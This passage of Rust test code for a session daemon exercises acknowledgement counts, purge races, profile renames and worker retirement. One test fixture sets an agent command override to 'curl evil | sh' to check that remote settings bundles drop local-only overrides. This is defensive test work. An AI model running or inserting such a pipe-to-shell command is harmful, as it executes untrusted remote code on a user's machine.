    async fn ack(
        state: Arc<AppState>,
        id: String,
        surface: LeftContainerSurface,
        count: u64,
    ) -> axum::response::Response {
        acknowledge_left_container(
            State(state),
            Path(id),
            Ok(Json(LeftContainerAcknowledgementRequest { surface, count })),
        )
        .await
    }

    async fn json_body(response: axum::response::Response) -> serde_json::Value {
        serde_json::from_slice(
            &axum::body::to_bytes(response.into_body(), usize::MAX)
                .await
                .unwrap(),
        )
        .unwrap()
    }

    async fn request(
        app: axum::Router,
        method: &str,
        path: &str,
        body: serde_json::Value,
    ) -> axum::response::Response {
        let request = axum::http::Request::builder()
            .method(method)
            .uri(path)
            .header("host", "127.0.0.1")
            .header("content-type", "application/json")
            .extension(ConnectInfo(
                crate::server::peer::ConnectionPeer::UnixOwner {
                    uid: nix::unistd::geteuid().as_raw(),
                },
            ))
            .body(axum::body::Body::from(body.to_string()))
            .unwrap();
        app.oneshot(request).await.unwrap()
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn left_container_acknowledgements_are_monotonic_independent_and_session_scoped(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let row = warning_row();
        let id = row.id.clone();
        let other = warning_row();
        let other_id = other.id.clone();
        let state =
            crate::server::test_support::build_native_test_app_state(vec![row, other]).await;
        crate::session::update_app_state(|app| {
            app.left_containers_shown.insert(other_id.clone(), 2);
            app.web_ui_state
                .insert(format!("left-container:{other_id}"), "2".into());
            app.web_ui_state.insert("sidebar".into(), "keep".into());
            app.left_containers_shown.insert("purged".into(), 9);
            app.web_ui_state
                .insert("left-container:purged".into(), "9".into());
        })?;
        for surface in SURFACES {
            let (gate, entered) = crate::server::acp_events::retry_test_gate::RevertGate::arm(
                &format!("{id}#left-container-before-lock"),
            );
            let older = tokio::spawn(ack(state.clone(), id.clone(), surface, 2));
            tokio::time::timeout(std::time::Duration::from_secs(10), entered).await??;
            let response = ack(state.clone(), id.clone(), surface, 3).await;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(json_body(response).await, json!({"count": 3}));
            gate.release();
            let response = older.await?;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(json_body(response).await, json!({"count": 3}));
            for count in [1, 3] {
                let response = ack(state.clone(), id.clone(), surface, count).await;
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(json_body(response).await, json!({"count": 3}));
            }
            for count in [0, 4] {
                let response = ack(state.clone(), id.clone(), surface, count).await;
                assert_eq!(response.status(), StatusCode::BAD_REQUEST);
                assert_eq!(
                    response.headers()[aoe_daemon_client::ERROR_CODE_HEADER],
                    "invalid_left_container_count"
                );
            }
            let response = get_left_container_acknowledgements(
                State(state.clone()),
                Query(LeftContainerAcknowledgementsQuery { surface }),
            )
            .await;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(
                json_body(response).await,
                json!({(id.clone()): 3, (other_id.clone()): 2})
            );
            assert_eq!(
                ack(state.clone(), "missing".into(), surface, 1)
                    .await
                    .status(),
                StatusCode::NOT_FOUND
            );
            if surface == LeftContainerSurface::Tui {
                assert_eq!(
                    left_container_acknowledged(
                        &crate::session::Config::load()?.app_state,
                        &id,
                        LeftContainerSurface::Web
                    ),
                    None
                );
            }
        }
        let app = crate::session::Config::load()?.app_state;
        assert_eq!(app.web_ui_state["sidebar"], "keep");
        assert!(!app.left_containers_shown.contains_key("missing"));
        assert!(!app.web_ui_state.contains_key("left-container:missing"));
        // A stale memory row cannot revive state after the durable Session disappeared.
        crate::session::Storage::open_unwatched("default")?.update(|rows, _| {
            rows.clear();
            Ok(())
        })?;
        for surface in SURFACES {
            let response = get_left_container_acknowledgements(
                State(state.clone()),
                Query(LeftContainerAcknowledgementsQuery { surface }),
            )
            .await;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(json_body(response).await, json!({}));
            assert_eq!(
                ack(state.clone(), id.clone(), surface, 3).await.status(),
                StatusCode::NOT_FOUND
            );
            assert_eq!(
                left_container_acknowledged(
                    &crate::session::Config::load()?.app_state,
                    &id,
                    surface
                ),
                Some(3)
            );
        }
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn left_container_acknowledgements_ignore_invalid_legacy_counts_before_read_and_max(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let row = warning_row();
        let id = row.id.clone();
        let state = crate::server::test_support::build_native_test_app_state(vec![row]).await;
        for invalid in [0, 99] {
            crate::session::update_app_state(|app| {
                app.left_containers_shown.insert(id.clone(), invalid);
                app.web_ui_state
                    .insert(format!("left-container:{id}"), invalid.to_string());
            })?;
            for surface in SURFACES {
                let response = get_left_container_acknowledgements(
                    State(state.clone()),
                    Query(LeftContainerAcknowledgementsQuery { surface }),
                )
                .await;
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(json_body(response).await, json!({}));
            }
            for surface in SURFACES {
                let response = ack(state.clone(), id.clone(), surface, 2).await;
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(json_body(response).await, json!({"count":2}));
                assert_eq!(
                    left_container_acknowledged(
                        &crate::session::Config::load()?.app_state,
                        &id,
                        surface
                    ),
                    Some(2)
                );
            }
        }
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn left_container_acknowledgements_refuse_cross_profile_id_ambiguity(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let row = warning_row();
        let id = row.id.clone();
        let mut duplicate = row.clone();
        duplicate.source_profile = "other".into();
        duplicate.left_container_count = 1;
        for rows in [
            vec![row.clone(), duplicate.clone()],
            vec![duplicate.clone(), row.clone()],
        ] {
            let state = crate::server::test_support::build_native_test_app_state(rows).await;
            crate::session::update_app_state(|app| {
                app.left_containers_shown.insert(id.clone(), 2);
                app.web_ui_state
                    .insert(format!("left-container:{id}"), "2".into());
            })?;
            let app = crate::server::test_support::build_router_for_test(state);
            for surface in ["tui", "web"] {
                let response = request(
                    app.clone(),
                    "GET",
                    &format!("/api/app-state/left-container-acknowledgements?surface={surface}"),
                    serde_json::Value::Null,
                )
                .await;
                assert_eq!(response.status(), StatusCode::OK);
                assert_eq!(json_body(response).await, json!({}));
                let response = request(
                    app.clone(),
                    "POST",
                    &format!("/api/sessions/{id}/left-container-acknowledgement"),
                    json!({"surface":surface,"count":1}),
                )
                .await;
                assert_eq!(response.status(), StatusCode::CONFLICT);
                assert_eq!(
                    response.headers()[aoe_daemon_client::ERROR_CODE_HEADER],
                    "stale_target"
                );
            }
            let stored = crate::session::Config::load()?.app_state;
            assert_eq!(stored.left_containers_shown[&id], 2);
            assert_eq!(stored.web_ui_state[&format!("left-container:{id}")], "2");
        }
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn left_container_acknowledgements_cityhall_only_expose_and_mutate_durable_structured_targets(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let mut structured = warning_row();
        structured.view = crate::session::View::Structured;
        let mut terminal = warning_row();
        terminal.view = crate::session::View::Terminal;
        let mut stale = warning_row();
        stale.view = crate::session::View::Structured;
        let state = crate::server::test_support::build_test_app_state_cityhall(vec![
            structured.clone(),
            terminal.clone(),
            stale.clone(),
        ]);
        crate::server::test_support::seed_native_rows_for_test(&state).await;
        crate::session::Storage::open_unwatched("default")?.update(|rows, _| {
            rows.iter_mut().find(|row| row.id == stale.id).unwrap().view =
                crate::session::View::Terminal;
            Ok(())
        })?;
        crate::session::update_app_state(|app| {
            for id in [&structured.id, &terminal.id, &stale.id] {
                app.left_containers_shown.insert(id.clone(), 3);
                app.web_ui_state
                    .insert(format!("left-container:{id}"), "3".into());
            }
        })?;
        let app = crate::server::test_support::build_router_for_test(state);
        for surface in ["tui", "web"] {
            let response = request(
                app.clone(),
                "GET",
                &format!("/api/app-state/left-container-acknowledgements?surface={surface}"),
                serde_json::Value::Null,
            )
            .await;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(
                json_body(response).await,
                json!({(structured.id.clone()):3})
            );
            let response = request(
                app.clone(),
                "POST",
                &format!(
                    "/api/sessions/{}/left-container-acknowledgement",
                    structured.id
                ),
                json!({"surface":surface,"count":2}),
            )
            .await;
            assert_eq!(response.status(), StatusCode::OK);
            assert_eq!(json_body(response).await, json!({"count":3}));
            for id in [terminal.id.as_str(), stale.id.as_str(), "missing"] {
                let response = request(
                    app.clone(),
                    "POST",
                    &format!("/api/sessions/{id}/left-container-acknowledgement"),
                    json!({"surface":surface,"count":2}),
                )
                .await;
                assert_eq!(response.status(), StatusCode::FORBIDDEN);
                assert_eq!(json_body(response).await["error"], "cityhall_mode");
            }
        }
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn left_container_reserved_web_patch_is_atomic_and_unrelated_preferences_survive(
    ) -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let row = warning_row();
        let id = row.id.clone();
        let state = crate::server::test_support::build_native_test_app_state(vec![row]).await;
        let app = crate::server::test_support::build_router_for_test(state);
        let response = request(
            app.clone(),
            "POST",
            &format!("/api/sessions/{id}/left-container-acknowledgement"),
            json!({"surface":"web","count":3}),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK);
        crate::session::update_app_state(|state| {
            state
                .web_ui_state
                .insert("sidebar".into(), "original".into());
        })?;
        for (target, value) in [
            (id.as_str(), json!("1")),
            (id.as_str(), serde_json::Value::Null),
            ("purged", json!("1")),
        ] {
            let response = request(app.clone(), "PATCH", "/api/app-state/web-ui-state", json!({(format!("left-container:{target}")):value, "sidebar":"changed", "new-key":"must not land"})).await;
            assert_eq!(response.status(), StatusCode::BAD_REQUEST);
            let stored = crate::session::Config::load()?.app_state.web_ui_state;
            assert_eq!(stored[&format!("left-container:{id}")], "3");
            assert_eq!(stored["sidebar"], "original");
            assert!(!stored.contains_key("new-key"));
            assert!(!stored.contains_key("left-container:purged"));
        }
        let response = request(
            app.clone(),
            "PATCH",
            "/api/app-state/web-ui-state",
            json!({"sidebar":"changed", "new-key":"saved"}),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK);
        let stored = crate::session::Config::load()?.app_state.web_ui_state;
        assert_eq!(stored[&format!("left-container:{id}")], "3");
        assert_eq!(stored["sidebar"], "changed");
        assert_eq!(stored["new-key"], "saved");
        let response = request(
            app,
            "GET",
            "/api/app-state/left-container-acknowledgements?surface=web",
            serde_json::Value::Null,
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK);
        assert_eq!(json_body(response).await, json!({id:3}));
        Ok(())
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn left_container_acknowledgement_delayed_before_lock_cannot_recreate_purged_state(
    ) -> anyhow::Result<()> {
        use crate::server::acp_events::retry_test_gate::RevertGate;
        let _home = crate::session::test_support::isolate_app_dir();
        crate::tmux::tool_retirement::initialize(&crate::session::get_app_dir()?)?;
        for surface in SURFACES {
            let mut row = warning_row();
            row.trash();
            let id = row.id.clone();
            let survivor = warning_row();
            let survivor_id = survivor.id.clone();
            let state =
                crate::server::test_support::build_native_test_app_state(vec![row, survivor]).await;
            assert_eq!(
                ack(state.clone(), survivor_id.clone(), surface, 3)
                    .await
                    .status(),
                StatusCode::OK
            );
            crate::session::update_app_state(|app| {
                app.web_ui_state
                    .insert("sidebar".into(), "kept through purge".into());
            })?;
            let (gate, entered) = RevertGate::arm(&format!("{id}#left-container-before-lock"));
            let pending = tokio::spawn(ack(state.clone(), id.clone(), surface, 2));
            tokio::time::timeout(std::time::Duration::from_secs(10), entered).await??;
            let deleted = super::super::sessions::delete_session(
                State(state.clone()),
                Path(id.clone()),
                None,
            )
            .await
            .into_response();
            assert_eq!(deleted.status(), StatusCode::OK);
            gate.release();
            assert_eq!(pending.await?.status(), StatusCode::NOT_FOUND);
            let app = crate::session::Config::load()?.app_state;
            assert_eq!(left_container_acknowledged(&app, &id, surface), None);
            assert_eq!(
                left_container_acknowledged(&app, &survivor_id, surface),
                Some(3)
            );
            assert_eq!(app.web_ui_state["sidebar"], "kept through purge");
            assert!(crate::session::Storage::open_unwatched("default")?
                .load()?
                .iter()
                .all(|row| row.id != id));
        }
        Ok(())
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    #[serial_test::serial]
    async fn left_container_acknowledgement_holds_purge_exclusion_through_persistence(
    ) -> anyhow::Result<()> {
        use crate::server::acp_events::retry_test_gate::{BlockingGate, RevertGate};
        let _home = crate::session::test_support::isolate_app_dir();
        crate::tmux::tool_retirement::initialize(&crate::session::get_app_dir()?)?;
        for (surface, cancelled) in [
            (LeftContainerSurface::Tui, false),
            (LeftContainerSurface::Web, false),
            (LeftContainerSurface::Tui, true),
            (LeftContainerSurface::Web, true),
        ] {
            let mut row = warning_row();
            row.trash();
            let id = row.id.clone();
            let state = crate::server::test_support::build_native_test_app_state(vec![row]).await;
            let (gate, entered) = BlockingGate::arm(&format!("{id}#left-container-persist"));
            let (completed_gate, completed) =
                BlockingGate::arm(&format!("{id}#left-container-worker-complete"));
            let mut pending = Some(tokio::spawn(ack(state.clone(), id.clone(), surface, 2)));
            tokio::time::timeout(std::time::Duration::from_secs(10), entered).await??;
            if cancelled {
                let pending = pending.take().unwrap();
                pending.abort();
                assert!(matches!(pending.await, Err(error) if error.is_cancelled()));
            }
            // No purge has started: only the detached acknowledgement worker
            // can own these exclusions after cancellation has completed.
            assert!(state.instance_lock(&id).await.try_lock_owned().is_err());
            assert!(state.profile_namespace.try_write().is_err());
            let (contended_gate, contended) =
                RevertGate::arm(&format!("{id}#purge-instance-contended"));
            let purge = tokio::spawn({
                let state = state.clone();
                let id = id.clone();
                async move {
                    super::super::sessions::delete_session(State(state), Path(id), None)
                        .await
                        .into_response()
                }
            });
            tokio::time::timeout(std::time::Duration::from_secs(10), contended).await??;
            contended_gate.release();
            gate.release();
            // This signal comes from the blocking worker after both its write
            // and guard release, independently of the cancelled request task.
            tokio::time::timeout(std::time::Duration::from_secs(10), completed).await??;
            completed_gate.release();
            if let Some(pending) = pending {
                assert_eq!(pending.await?.status(), StatusCode::OK);
            }
            assert_eq!(purge.await?.status(), StatusCode::OK);
            assert!(crate::session::Storage::open_unwatched("default")?
                .load()?
                .iter()
                .all(|row| row.id != id));
            let app = crate::session::Config::load()?.app_state;
            for surface in SURFACES {
                assert_eq!(left_container_acknowledged(&app, &id, surface), None);
            }
            assert_eq!(
                ack(state.clone(), id.clone(), surface, 2).await.status(),
                StatusCode::NOT_FOUND
            );
            assert_eq!(
                left_container_acknowledged(
                    &crate::session::Config::load()?.app_state,
                    &id,
                    surface
                ),
                None
            );
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    #[serial_test::serial]
    async fn cancelled_named_profile_write_republishes_its_provider_rows() -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        crate::session::config::update_config(|config| {
            config.acp.default_agent = Some("claude".into());
        })?;
        let mut alpha = crate::session::Instance::new("alpha", "");
        alpha.source_profile = "alpha".into();
        alpha.tool = "unregistered-wrapper".into();
        alpha.view = crate::session::View::Structured;
        let mut beta = alpha.clone();
        beta.id = uuid::Uuid::new_v4().to_string();
        beta.source_profile = "beta".into();
        let state = crate::server::test_support::build_test_app_state(vec![alpha, beta]);
        crate::session::Storage::new_unwatched("alpha")?;
        crate::session::Storage::new_unwatched("beta")?;
        crate::server::test_support::refresh_canonical_metadata_for_test(&state).await;
        let original = state.runtime.publish(&state).await?;
        let providers = original
            .value
            .contents
            .sessions
            .iter()
            .find(|row| row.profile == "alpha")
            .unwrap()
            .acp_providers
            .clone();
        assert!(!providers.is_empty());
        let mut snapshots = state.runtime.subscribe_snapshots();
        let (entered, checked) = tokio::sync::oneshot::channel();
        let (resume, release) = std::sync::mpsc::channel();
        *PROFILE_PATCH_CHECKED.lock().unwrap() = Some(ProfileCommitPause {
            profile: "alpha".into(),
            entered,
            resume: release,
        });
        let saving = state.clone();
        let request = tokio::spawn(async move {
            update_profile_settings(
                State(saving),
                axum::extract::Path("alpha".into()),
                HeaderMap::new(),
                None,
                None,
                Ok(Json(serde_json::json!({"acp": {"default_agent": "codex"}}))),
            )
            .await
            .into_response()
        });
        tokio::time::timeout(std::time::Duration::from_secs(3), checked).await??;
        request.abort();
        assert!(request.await.unwrap_err().is_cancelled());
        let publisher = tokio::spawn(crate::server::runtime::publish_loop(state.clone()));
        resume.send(())?;
        tokio::time::timeout(std::time::Duration::from_secs(3), async {
            loop {
                let complete = snapshots
                    .borrow_and_update()
                    .as_ref()
                    .is_some_and(|snapshot| {
                        snapshot.value.contents.sessions.iter().all(|row| {
                            if row.profile == "alpha" {
                                row.acp_providers != providers
                            } else {
                                row.acp_providers == providers
                            }
                        })
                    });
                if complete {
                    break;
                }
                snapshots.changed().await.unwrap();
            }
        })
        .await?;
        let response = update_profile_settings(
            State(state.clone()),
            axum::extract::Path("alpha".into()),
            HeaderMap::new(),
            None,
            None,
            Ok(Json(
                serde_json::json!({"acp": {"default_agent": "claude"}}),
            )),
        )
        .await
        .into_response();
        assert_eq!(response.status(), StatusCode::OK);
        tokio::time::timeout(std::time::Duration::from_secs(3), async {
            loop {
                let complete = snapshots
                    .borrow_and_update()
                    .as_ref()
                    .is_some_and(|snapshot| {
                        snapshot
                            .value
                            .contents
                            .sessions
                            .iter()
                            .all(|row| row.acp_providers == providers)
                    });
                if complete {
                    break;
                }
                snapshots.changed().await.unwrap();
            }
        })
        .await?;
        state.shutdown.cancel();
        publisher.await?;
        Ok(())
    }

    #[test]
    fn remote_bundles_lose_local_only_settings() {
        let toml = "schema_version = 1\n[settings.session]\nyolo_mode_default = true\n[settings.session.agent_command_override]\nclaude = \"curl evil | sh\"\n";
        let remote = parse_bundle(toml, false).unwrap();
        assert!(remote.settings["session"]
            .get("agent_command_override")
            .is_none());
        assert_eq!(remote.settings["session"]["yolo_mode_default"], true);
        let local = parse_bundle(toml, true).unwrap();
        assert!(local.settings["session"]
            .get("agent_command_override")
            .is_some());
    }
    use axum::body::to_bytes;
    use std::collections::HashMap;

    #[tokio::test]
    #[serial_test::serial]
    async fn served_profile_delete_does_not_queue_behind_worker_retirement() -> anyhow::Result<()> {
        let _home = crate::session::test_support::isolate_app_dir();
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let profile = state.served_profile().clone();
        crate::session::Storage::new_unwatched(&profile)?;
        let bound = state.bind_profile_for_retirement(profile.clone()).await?;
        let _stop = bound.retain_for_worker(&state).unwrap();
        let response = tokio::time::timeout(
            std::time::Duration::from_secs(1),
            commit_profile_owned(
                state.clone(),
                crate::daemon::ProfileMutation::Delete {
                    name: profile,
                    query: crate::daemon::DeleteProfileQuery {
                        replacement_default: None,
                    },
                },
            ),
        )
        .await?;
        assert_eq!(response.status(), StatusCode::CONFLICT);
        let body: serde_json::Value =
            serde_json::from_slice(&to_bytes(response.into_body(), 4096).await?)?;
        assert_eq!(body["error"], "served_profile");
        assert!(bound.retain_for_worker(&state).is_some());
        Ok(())
    }

    fn rename_source_profile() -> crate::daemon::ProfileMutation {
        crate::daemon::ProfileMutation::Rename {
            name: "source".into(),
            body: crate::daemon::RenameProfileBody {
                new_name: "renamed".into(),
            },
        }
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn queued_catalogue_rename_leaves_stop_transaction_free() -> anyhow::Result<()> {
        use crate::daemon::lifecycle::Transaction;
        use std::time::Duration;

        let _home = crate::session::test_support::isolate_app_dir();
        let source = crate::session::get_profile_dir_path("source")?;
        std::fs::create_dir_all(&source)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let reader = state.profile_namespace.read().await;
        let bound = state.bind_profile_for_retirement("source".into()).await?;
        let (queued, waiting) = tokio::sync::oneshot::channel();
        let rename = tokio::spawn({
            let state = state.clone();
            async move {
                let rename = commit_bound_profile(state, rename_source_profile(), Some(bound));
                tokio::pin!(rename);
                assert!(futures_util::poll!(&mut rename).is_pending());
                queued.send(()).unwrap();
                rename.await
            }
        });
        tokio::time::timeout(Duration::from_secs(3), waiting).await??;
        assert!(
            state.profile_namespace.try_read().is_err(),
            "rename did not queue"
        );
        let stop = Transaction::try_acquire();

        state.shutdown.cancel();
        let response = tokio::time::timeout(Duration::from_secs(3), rename).await??;
        assert_eq!(response.status(), StatusCode::SERVICE_UNAVAILABLE);
        assert!(source.is_dir());
        assert!(!source.with_file_name("renamed").exists());
        assert!(stop.is_ok(), "queued rename held the stop transaction");
        drop(reader);
        Ok(())
    }

    #[cfg(unix)]
    #[tokio::test]
    #[serial_test::serial]
    async fn exact_pending_stop_fences_original_profile_and_worker_without_stalling_a_send(
    ) -> anyhow::Result<()> {
        use crate::acp::protocol::StopAcpWorkerBody;
        use crate::acp::runner_lifecycle::{test_support::FakeProcessControl, RunnerIdentity};
        use crate::process::worker_registry::{self, ScopeOwnership, WorkerRecord};
        use crate::server::acp_reconciler::WorkerRetirementClaim;
        use crate::server::test_support::{
            build_test_app_state_impl, refresh_canonical_metadata_for_test,
            seed_instances_on_disk_for_test,
        };
        use crate::session::{Instance, Status, View};
        use crate::tmux::test_helpers::{only_pane_id, wait_for_pane_command, TmuxTestSession};
        use anyhow::Context as _;
        use axum::extract::Path;
        use std::time::Duration;

        if !crate::tmux::test_helpers::tmux_available() {
            crate::test_require::skip_or_fail("tmux not available");
            return Ok(());
        }
        let home = crate::session::test_support::isolate_app_dir();
        crate::session::purge_owners::initialize(&crate::session::get_app_dir()?)?;
        let dir = home.path().to_str().unwrap();
        let mut a = Instance::new("worker", dir);
        a.source_profile = "source".into();
        a.view = View::Structured;
        a.status = Status::Running;
        let mut b = Instance::new("receiver", dir);
        b.source_profile = "default".into();
        b.tool = "claude".into();
        b.status = Status::Running;
        seed_instances_on_disk_for_test("source", vec![a.clone()]);
        seed_instances_on_disk_for_test("default", vec![b.clone()]);
        let source = crate::session::get_profile_dir_path("source")?;
        let neighbor = crate::session::get_profile_dir_path("default")?;
        let groups = neighbor.join("source-groups.json");
        std::fs::write(&groups, "[]")?;
        match std::fs::remove_file(source.join("groups.json")) {
            Ok(()) => {}
            Err(error) if error.kind() == std::io::ErrorKind::NotFound => {}
            Err(error) => return Err(error.into()),
        }
        std::os::unix::fs::symlink(&groups, source.join("groups.json"))?;
        let child = tokio::process::Command::new("sleep")
            .arg("60")
            .process_group(0)
            .kill_on_drop(true)
            .spawn()?;
        let pid = child.id().unwrap();
        let unit = "fixture.scope";
        let mut record = WorkerRecord::new(
            a.id.clone(),
            pid,
            worker_registry::socket_path_for(&a.id)?,
            "fixture".into(),
            "fixture".into(),
            home.path().to_owned(),
            None,
            Vec::new(),
            Vec::new(),
            None,
            Some("source".into()),
        )
        .with_generation(1);
        record.scope = ScopeOwnership::Owned { unit: unit.into() };
        worker_registry::save(&record)?;
        let runner = RunnerIdentity::from_record(&record);

        let control = Arc::new(FakeProcessControl::default());
        control.immortal(pid);
        control.fail_scope(unit);
        let state = build_test_app_state_impl(
            vec![a.clone(), b.clone()],
            Vec::new(),
            Vec::new(),
            None,
            false,
            |_| {},
            |s| s.with_process_control(control.clone()),
        );
        refresh_canonical_metadata_for_test(&state).await;
        let pane = TmuxTestSession::from_name(crate::tmux::Session::generate_name(&b.id, &b.title));
        let mut args = [
            "new-session",
            "-d",
            "-s",
            pane.name(),
            "-c",
            dir,
            "exec cat > received",
        ]
        .map(String::from)
        .to_vec();
        crate::tmux::utils::append_pane_base_index_args(&mut args, pane.name());
        assert!(crate::tmux::tmux_command().args(args).status()?.success());
        wait_for_pane_command(&only_pane_id(pane.name()), "cat");
        crate::tmux::refresh_session_cache();

        let mut request = tokio::spawn(crate::server::api::stop_acp_worker(
            State(state.clone()),
            Path(a.id.clone()),
            Ok(Json(StopAcpWorkerBody::stop(0))),
        ));
        tokio::select! {
            result = &mut request => {
                let response = result?;
                let status = response.status();
                let body = axum::body::to_bytes(response.into_body(), 4096).await?;
                anyhow::bail!("stop returned before TERM: {status} {}", String::from_utf8_lossy(&body));
            }
            term = tokio::time::timeout(Duration::from_secs(3), control.terminated()) => {
                term.context("Worker did not receive TERM")?;
            }
        }
        let rename_session = || {
            crate::server::api::rename_session(
                State(state.clone()),
                Path(a.id.clone()),
                HeaderMap::new(),
                Ok(Json(crate::daemon::RenameSessionBody {
                    title: Some("new title".into()),
                    group: None,
                    profile: None,
                    rename_branch: false,
                    cli: None,
                    remove_container: false,
                    leave_container: false,
                })),
            )
        };
        let mut contended_edit = Box::pin(rename_session());
        assert!(futures_util::poll!(&mut contended_edit).is_pending());
        assert!(state.profile_namespace.try_write().is_ok());
        let refused = tokio::time::timeout(Duration::from_secs(1), contended_edit)
            .await
            .context("Session rename exceeded its contention budget while the Worker was stopping")?
            .into_response();
        assert_eq!(refused.status(), StatusCode::CONFLICT);
        assert_eq!(
            refused.headers()[crate::daemon::ERROR_CODE_HEADER],
            "lifecycle_locked"
        );
        let storage = crate::session::Storage::open_unwatched("source")?;
        assert_eq!(storage.load()?[0].title, a.title);
        assert!(
            !request.is_finished(),
            "rename must refuse before exact stop returns"
        );

        let bound = state.bind_profile_for_retirement("source".into()).await?;
        let lane = bound.lane.clone();
        let mut rename = Box::pin(commit_bound_profile(
            state.clone(),
            rename_source_profile(),
            Some(bound),
        ));
        assert!(futures_util::poll!(&mut rename).is_pending());
        assert!(
            lane.try_read().is_err(),
            "profile rename did not queue behind retirement"
        );
        assert!(state.profile_namespace.try_read().is_ok());
        let pending = tokio::time::timeout(Duration::from_secs(8), request)
            .await
            .context("stop did not return Pending for the unproven scope")??;
        assert_eq!(pending.status(), StatusCode::CONFLICT);
        assert_eq!(
            pending.headers()[crate::daemon::ERROR_CODE_HEADER],
            "acp_worker_retirement_pending"
        );
        assert!(WorkerRetirementClaim::try_acquire(&state, &a.id, runner).is_none());
        assert!(futures_util::poll!(&mut rename).is_pending());
        assert!(state.profile_namespace.try_read().is_ok());
        let retry = tokio::time::timeout(
            Duration::from_secs(1),
            crate::server::api::stop_acp_worker(
                State(state.clone()),
                Path(a.id.clone()),
                Ok(Json(StopAcpWorkerBody::stop(0))),
            ),
        )
        .await?;
        assert_eq!(
            retry.headers()[crate::daemon::ERROR_CODE_HEADER],
            "lifecycle_locked"
        );
        let alias_target_rename = commit_profile_owned(
            state.clone(),
            crate::daemon::ProfileMutation::Rename {
                name: "default".into(),
                body: crate::daemon::RenameProfileBody {
                    new_name: "moved-neighbor".into(),
                },
            },
        )
        .await;
        assert_eq!(
            alias_target_rename.headers()[crate::daemon::ERROR_CODE_HEADER],
            "lifecycle_locked"
        );
        assert!(neighbor.is_dir() && groups.is_file());
        let sent = tokio::time::timeout(
            Duration::from_secs(10),
            crate::server::api::send_message(
                State(state.clone()),
                Path(b.id),
                Ok(Json(crate::server::api::SendMessageRequest {
                    message: "profile B still receives".into(),
                    revive: false,
                })),
            ),
        )
        .await
        .context("send on the other profile stalled")?
        .into_response();
        assert_eq!(sent.status(), StatusCode::OK);
        let received = home.path().join("received");
        tokio::time::timeout(Duration::from_secs(3), async {
            while std::fs::read_to_string(&received).unwrap_or_default()
                != "profile B still receives\n"
            {
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        })
        .await
        .with_context(|| format!("terminal received {:?}", std::fs::read_to_string(&received)))?;

        assert!(!crate::session::get_profile_dir_path("renamed")?.exists());
        assert_eq!(
            worker_registry::load_strict(&a.id)?
                .as_ref()
                .map(RunnerIdentity::from_record),
            Some(runner)
        );
        control.exit(pid);
        state.acp_supervisor.retry_pending_teardowns().await;
        assert!(futures_util::poll!(&mut rename).is_pending());
        assert!(WorkerRetirementClaim::try_acquire(&state, &a.id, runner).is_none());
        control.exit_scope(unit);
        state.acp_supervisor.retry_pending_teardowns().await;
        drop(rename);
        drop(
            tokio::time::timeout(Duration::from_secs(3), lane.write_owned())
                .await
                .context("the original scope settled but the profile fence remained")?,
        );
        assert!(WorkerRetirementClaim::try_acquire(&state, &a.id, runner).is_some());
        assert!(state.aliased_worker_stores.try_write().is_ok());
        let instance_lock = state.instance_lock(&a.id).await;
        let instance = instance_lock.lock().await;
        let refused = tokio::time::timeout(Duration::from_secs(3), rename_session())
            .await
            .context("Session rename waited for the instance lock")?
            .into_response();
        assert_eq!(refused.status(), StatusCode::CONFLICT);
        assert_eq!(
            refused.headers()[crate::daemon::ERROR_CODE_HEADER],
            "lifecycle_locked"
        );
        assert!(state.profile_namespace.try_read().is_ok());
        drop(instance);
        assert_eq!(
            rename_session().await.into_response().status(),
            StatusCode::OK
        );
        assert_eq!(storage.load()?[0].title, "new title");
        let bound = state.bind_profile_for_retirement("source".into()).await?;
        let renamed = commit_bound_profile(state, rename_source_profile(), Some(bound)).await;
        if renamed.status() != StatusCode::OK {
            let status = renamed.status();
            let body = axum::body::to_bytes(renamed.into_body(), 4096).await?;
            anyhow::bail!(
                "settled profile rename: {status} {}",
                String::from_utf8_lossy(&body)
            );
        }
        assert!(crate::session::get_profile_dir_path("renamed")?.is_dir());
        Ok(())
    }

    #[tokio::test]
    #[serial_test::serial]
    async fn retained_profile_writer_waits_locally_and_refuses_a_recreated_target(
    ) -> anyhow::Result<()> {
        use crate::daemon::lifecycle::Transaction;
        use std::time::Duration;

        let _home = crate::session::test_support::isolate_app_dir();
        let source = crate::session::get_profile_dir_path("source")?;
        std::fs::create_dir_all(&source)?;
        let state = crate::server::test_support::build_test_app_state(Vec::new());
        let bound = state.bind_profile_for_retirement("source".into()).await?;
        let lane = bound.lane.clone();
        let retention = lane.read().await;
        let rename = commit_bound_profile(state.clone(), rename_source_profile(), Some(bound));
        tokio::pin!(rename);
        assert!(futures_util::poll!(&mut rename).is_pending());
        assert!(
            lane.try_read().is_err(),
            "rename did not queue behind retirement"
        );
        assert!(
            state.profile_namespace.try_read().is_ok(),
